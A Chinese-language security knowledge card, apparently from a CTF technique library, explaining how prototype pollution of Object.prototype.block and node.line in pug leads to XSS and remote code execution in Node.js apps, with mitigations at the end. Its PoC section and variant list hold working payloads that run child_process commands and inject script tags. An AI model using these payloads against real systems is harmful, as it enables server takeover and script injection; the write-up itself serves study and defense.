---
id: web-nodejs-prototype-pollution-pug-block-line-ast-injection-rce
title: pug AST Injection：原型污染 Object.prototype.block 注入 Text 节点 + node.line 拼进 debug 代码，固定模板编译触发 RCE（blitzprop）
type: scenario
domain: web
path: web/nodejs/prototype-pollution
technique: pug-block-line-ast-injection-prototype-pollution-rce
aliases:
- BlitzProp
- pug AST Injection
- Object.prototype.block
- pug_debug_line 注入
- 模板固定仍可 RCE
- flat.unflatten 原型链污染
tags:
- web
- nodejs
- prototype-pollution
- ast-injection
- pug
- template-engine
- rce
- ctf
cve: []
severity: high
confidence: high
status: verified
created: '2026-11-13'
updated: '2026-11-13'
verification:
  verified_by: verifier-V708
  verified_at: '2026-11-13T23:06:36+08:00'
  notes: 已对照原文及 12 图核对；pug 3.0.3 实测复现 XSS 输出与 block.line 注入 RCE；修正“node.line 继承”表述并删除无依据 CVE 字样，compileDebug 默认值按 pug-code-gen 源码修正（未显式 false 即生效）；BlitzProp 的 flat.unflatten 链路为原文转述，未复现该 docker
---

## 一句话结论

服务端用 pug 编译模板（模板内容固定、用户只控制数据）时，只要上游存在原型链污染，就能把伪造的 AST 节点写进 `Object.prototype.block`：pug 的 `walkAST` 在 `Code/While/Tag` 等节点上执行 `if (ast.block)` 时会读到继承来的 `block` 并递归解析，把注入的 `Text` 节点混进语法树；再在注入节点上携带 `node.line` 任意 JS 表达式，codegen 的 debug 分支 `';pug_debug_line = ' + node.line` 会把它原样拼进生成函数体，`new Function` 编译执行即 RCE（HackTheBox BlitzProp 类题：`flat.unflatten` 污染 + `pug.compile`）。

## 原理

- **模板引擎流水线**：模板源码 → 词法/语法分析生成 AST → codegen 生成 JS 函数字符串 → `new Function` 编译 → 渲染数据。攻击者不控制模板时，最后的执行仍可能被 AST 内容影响。
- **AST 遍历读取继承属性**：pug 的 `walkAST` 对 `Code`/`While`/`Tag` 等节点执行 `if (ast.block) { ast.block = walkAST(ast.block, ...) }`；AST 节点是普通对象，`ast.block` 在自身没有该属性时会沿原型链找到 `Object.prototype.block`。污染 `Object.prototype.block = {type:'Text', val:'<script>...'}` 即让每个节点都“长出一个 block”，该 Text 节点最终被拼进输出 HTML——XSS 变体；`val` 换成恶意内容即可控制模板输出。
- **codegen 把 line 拼进代码**：pug-code-gen 在 `debug && node.debug !== false && node.type !== 'Block'` 分支中执行 `';pug_debug_line = ' + node.line`，`node.line` 未做任何转义/类型校验。把污染值设为 `'console.log(process.mainModule.require("child_process").execSync("id").toString())'`，生成的模板函数体里就出现 `;pug_debug_line = console.log(...execSync(...))`，函数一执行即命令执行。
- **为什么固定模板也能打**：污染发生在编译之前，AST 是编译期产物；受影响的是 codegen 读取“节点属性”的路径，而非模板文本本身。
- **前置污染链**：BlitzProp 中 `const { song } = unflatten(req.body)` 使用的 `flat.unflatten` 允许攻击者在 JSON 里写 `"__proto__.block": {...}`，把属性写到 `Object.prototype`，随后同一请求内 `pug.compile(...)` 即触发。
- **版本边界**：是否进入 debug 分支取决于 `compileDebug` 选项——pug-code-gen 中为 `this.debug = false !== options.compileDebug`，即未显式设为 false 时默认开启（pug 3.0.3 实测默认仍可触发）；显式 `{compileDebug: false}` 时该注入点失效。

## 触发条件

- Node.js Web 应用使用 pug（旧名 jade）在请求处理路径中编译模板。
- 存在任意原型链污染入口（unflatten、merge、JSON 解析后深拷贝等），可在编译前写入 `Object.prototype`。
- pug 编译时 `compileDebug` 未显式设为 false（默认生效），且模板中存在会读取 `node.line` 的节点。
- 模板内容可固定，攻击者只需控制请求数据。

## 利用步骤

1. 确认原型污染入口（如 `flat.unflatten(req.body)`、lodash.merge 等）能写入 `__proto__`。
2. 在同一请求中同时带上业务字段（通过代码里的条件判断，如 song.name 命中白名单）与污染字段：
   `"__proto__.block": {"type":"Text","line":"<JS 表达式>"}`。
3. 服务端执行 `pug.compile('<固定模板>')({...})`：`walkAST` 读到继承的 block，codegen 读取继承的 line，把表达式拼进函数体。
4. 渲染触发编译后的模板函数，JS 表达式执行（RCE）；若只注入 `Text.val` 则为模板 XSS。

## PoC

```javascript
// 本地验证：原型污染 + pug AST injection → RCE
const pug = require('pug');
Object.prototype.block = {
  type: 'Text',
  line: `console.log(process.mainModule.require('child_process').execSync('id').toString())`
};
const fn = pug.compile('h1= msg', {});
fn({ msg: 'It works' });   // 渲染时执行 id

// BlitzProp HTTP 请求（Express + flat.unflatten + pug.compile）
// POST /api/submit
// {
//   "song.name": "The Goose went wild",
//   "__proto__.block": {
//     "type": "Text",
//     "line": "process.mainModule.require('child_process').exec('id > /tmp/pwned')"
//   }
// }
```

## 变体与关联

- XSS 变体：`Object.prototype.block = {"type":"Text","val":"<script>alert(origin)</script>"}`，无需 RCE 即可向固定模板输出注入脚本。
- 与库内 `web-nodejs-prototype-pollution-jade-line-debugitem-rce` 对比：该卡污染 `Object.prototype.self` + `line`，利用 jade `Compiler.visit` 的 `new jade.DebugItem(<node.line>)`；本篇是 pug 的 `ast.block` 节点注入 + `pug_debug_line` 赋值，注入字段与 sink 文本不同。
- 与 `web-nodejs-prototype-pollution-ejs-destructuredlocals-rce`、`web-nodejs-prototype-pollution-hogan-delimiters-indent-rce` 等卡同属“原型污染 → 模板编译代码注入”家族。
- Blade 引擎的 attributes `for...in` AST Injection 见关联卡 `web-nodejs-prototype-pollution-blade-attribute-ast-injection-rce`。

## 检测与防御

- 修复原型链污染入口：unflatten/merge/深拷贝禁止 `__proto__`、`constructor`、`prototype` 键，或用 `Object.create(null)`/`Object.freeze(Object.prototype)`。
- pug 编译显式设置 `compileDebug: false`，并升级到已对 AST/line 做校验的版本；不要用不可信数据驱动任何编译选项。
- 代码审计关注 `for...in`、未做 `hasOwnProperty` 判断的 AST/配置对象访问。
- WAF/日志监控 JSON 中的 `__proto__`、`constructor.prototype` 键名。
